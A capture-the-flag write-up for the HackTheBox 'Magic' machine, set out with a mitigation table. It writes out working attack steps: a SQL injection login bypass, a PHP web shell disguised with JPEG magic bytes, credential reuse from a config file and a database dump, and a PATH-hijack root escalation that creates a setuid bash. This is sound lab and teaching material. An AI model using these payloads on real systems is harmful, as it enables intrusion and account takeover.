# Magic: HackTheBox Writeup

**Difficulty:** Medium
**OS:** Linux
**IP:** 10.10.x.x

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [SQL Injection Authentication Bypass](#2-sql-injection-authentication-bypass)
3. [File Upload: Magic Bytes and Extension Bypass](#3-file-upload-magic-bytes-and-extension-bypass)
4. [Credential Reuse: Database to System Account](#4-credential-reuse-database-to-system-account)
5. [Privilege Escalation: PATH Hijack via sysinfo](#5-privilege-escalation-path-hijack-via-sysinfo)


   ---

   ## 1. Reconnaissance

   ### TCP Scan

   ```bash
   nmap -T4 -sV -sC -n -Pn 10.10.x.x
   ```

   **Results:**
- Port 22: SSH
- Port 80: HTTP

Only two services exposed, and one of them is SSH. The web application on port 80 is the only realistic way in.

### Web Enumeration

The site identified itself as `magic.htb`. Added it to `/etc/hosts`:

```bash
echo "10.10.x.x magic.htb" | sudo tee -a /etc/hosts
```


       The homepage was an image gallery with a note at the bottom: "Please login to upload images." That's a login form and a file upload feature in one sentence, which narrows the likely attack surface considerably before any fuzzing even starts.

       ```bash
       ffuf -w /usr/share/wordlists/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt -u http://magic.htb/FUZZ
       ```

       Nothing useful turned up. The login form was the way in, not a hidden path.

       ---

       ## 2. SQL Injection Authentication Bypass

       ### Testing the Login Form

       With no credentials to work with, the login form was the obvious next thing to test. A single quote in the username field:

       ```
       '
       ```

       produced no visible error, just a failed login. That's not conclusive on its own, so the next step was a payload designed to always evaluate true:

       ```
       ' OR 1=1 -- -
       ```

       This logged straight in.

       ### The Vulnerability

       The login query was almost certainly built by concatenating the submitted username directly into a SQL string, something close to:

       ```sql
       SELECT * FROM users WHERE username = '<input>' AND password = '<input>'
       ```

       The payload closes the username string early with its own `'`, adds `OR 1=1` so the `WHERE` clause is true for every row regardless of what the real credentials are, then `-- -` comments out whatever the query had left, including the password check. The database returns the first user in the table and the application treats that as a valid login. No parameterization, no escaping, the raw input became part of the query logic instead of staying data.

       ---

       ## 3. File Upload: Magic Bytes and Extension Bypass

       ### The Upload Restriction

       Once authenticated, the application allowed uploading image files, restricted to:

       - JPG
       - JPEG
       - PNG


      ### First Attempt: Magic Bytes Alone

      Added a valid JPEG header to a PHP payload:

      ```bash
      echo -e '\xff\xd8\xff\xe0\x00\x10JFIF' > shell.php.jpg
      echo '<?php system($_GET["cmd"]); ?>' >> shell.php.jpg
      ```

      The upload succeeded and the file was reachable at `http://magic.htb/images/uploads/shell.php.jpg`. Requesting `?cmd=id` did nothing, though: the server serves `.jpg` as a static image regardless of what bytes come after the header, so the PHP inside never executes. Valid magic bytes get a file past the upload check, but they don't make Apache treat it as PHP.

      ### Bypassing the Extension Check

      The upload was intercepted in Burp Suite before the request completed. The application validates the file by its content (the magic bytes), but the extension it saves the file under comes straight from the filename in the multipart request, which the client controls.

      With the request intercepted:

      1. Kept the JPEG magic bytes and PHP payload from the file above.
2.       Changed the filename in the multipart body from `shell.php.jpg` to `shell.php`.
3.       Forwarded the request.


    The content check passed (still valid JPEG magic bytes), but the file landed on disk as `shell.php`, an extension Apache does execute. That's the actual bug: the validation and the persistence step trust two different, disconnected pieces of the same request.

    ---

    ## 4. Credential Reuse: Database to System Account

### Finding the Application Config

Already had a shell as `www-data` from the file upload. Checked the web root:

```bash
cd /var/www/Magic
ls -la
```

A file with an unusual extension stood out: `db.php5`. Reading it revealed the application's database credentials:

```
Username: theseus
Password: iamkingtheseus
```

### Dumping the Database

With working MySQL credentials:

```bash
mysqldump -u theseus -piamkingtheseus Magic
```

The dump included a login table with a second set of credentials, this time for the web application's admin account:

```
admin : Th3s3usW4sK1ng
```

### Password Reuse: su theseus

`theseus` is also a real system account. That admin password recovered from the database dump turned out to be reused there too:

```bash
su theseus
```

It worked. Same failure mode seen elsewhere on this box: a password created for one purpose, an application account, a database user, ends up protecting something else entirely.

---

## 5. Privilege Escalation: PATH Hijack via sysinfo

### SUID Enumeration

A SUID sweep turned up a non-standard binary:

```
-rwsr-x--- 1 root users /bin/sysinfo
```

Owned by root, SUID set, and executable by the `users` group, which `theseus` belongs to. A custom, root-owned, group-executable binary is worth investigating before anything else on the box.

### Understanding the Vulnerability

`sysinfo` gathers system information by shelling out to standard Linux utilities, `fdisk` among them, calling them by name rather than by absolute path. Because the binary is SUID root, whatever it executes runs with root privileges, and because it trusts `PATH` to resolve those names, an attacker who controls `PATH` controls what actually gets executed.

This is the same underlying bug as Pandora's `pandora_backup` and BoardLight's `enlightenment_sys` elsewhere in this repo. Different specific mechanism each time, same root cause: a privileged process trusts something it shouldn't, whether that's an environment variable or a path-prefix check, and root falls out the other side.

### Exploitation

Built a fake `fdisk` that escalates instead of reporting disk info:

```bash
echo '#!/bin/bash' > /tmp/fdisk
echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' >> /tmp/fdisk
chmod +x /tmp/fdisk
```

Prepended `/tmp` to `PATH` so the shell finds the fake binary first:

```bash
export PATH=/tmp:$PATH
```

Ran the SUID binary:

```bash
/bin/sysinfo
```

Internally, `sysinfo` calls `fdisk` unqualified. The shell resolves that name using `PATH`, finds `/tmp/fdisk` before the real one, and executes it as root, because `sysinfo` itself is running as root.

### Result

```bash
/tmp/bash -p
whoami
# root
```

---

## Attack Chain Summary

```
nmap: SSH + HTTP only
↓
magic.htb: image gallery, login required to upload
↓
SQLi auth bypass: ' OR 1=1 -- -
↓
authenticated to upload panel
↓
file upload: valid JPEG magic bytes + .php extension via Burp
↓
reverse shell as www-data
↓
db.php5: theseus database credentials
↓
mysqldump: admin:Th3s3usW4sK1ng recovered from login table
↓
password reuse: su theseus
↓
SUID /bin/sysinfo calls fdisk without an absolute path
↓
PATH hijack: fake fdisk executed as root
↓
root
```

## Lessons Learned

| Finding | Impact | Mitigation |
|---|---|---|
| Login query built by string concatenation | Full authentication bypass via `' OR 1=1 -- -` | Use parameterized queries everywhere user input reaches SQL |
| File type validated by content, extension trusted from the request | Magic-byte-valid upload saved with an executable extension, leading to RCE | Enforce the saved extension server-side from a fixed allowlist, independent of the client-supplied filename |
| Database credentials stored in a web-accessible config file | One file read away from full database access | Treat all config files as secrets regardless of extension; restrict DB account privileges |
| Password reused between an application login and a real system account | DB dump password became a valid `su` login | Never reuse application-layer passwords for system accounts |
| SUID binary calling external tools by name only | Root-level PATH hijack | Call system binaries by absolute path and reset `PATH` at the start of any SUID/privileged program |

## Key Concepts

**Validating content and trusting the filename are two different checks.** Confirming a file's magic bytes tells you what the content looks like, not what extension it will be saved under. Both need to be enforced server-side, and neither one implies the other.

**PATH hijacking keeps showing up in this repo's SUID findings.** Same failure as `enlightenment_sys` in BoardLight: a privileged process trusts something from an untrusted environment, whether that's a `PATH` lookup or a path-prefix check, and root falls out the other side.

**Credential reuse chains small findings into full compromise.** A config file credential led to a database dump, which surfaced an admin password, which was valid for a real shell account. Individually these are moderate findings. Chained, they're the difference between www-data and a user shell.

## Tools Used

- `nmap`: port and service enumeration
- `ffuf`: directory fuzzing
- Burp Suite: intercepting and modifying the upload request
- `netcat`: reverse shell listener
- `mysqldump`: database extraction
- LinEnum: SUID/privilege escalation enumeration
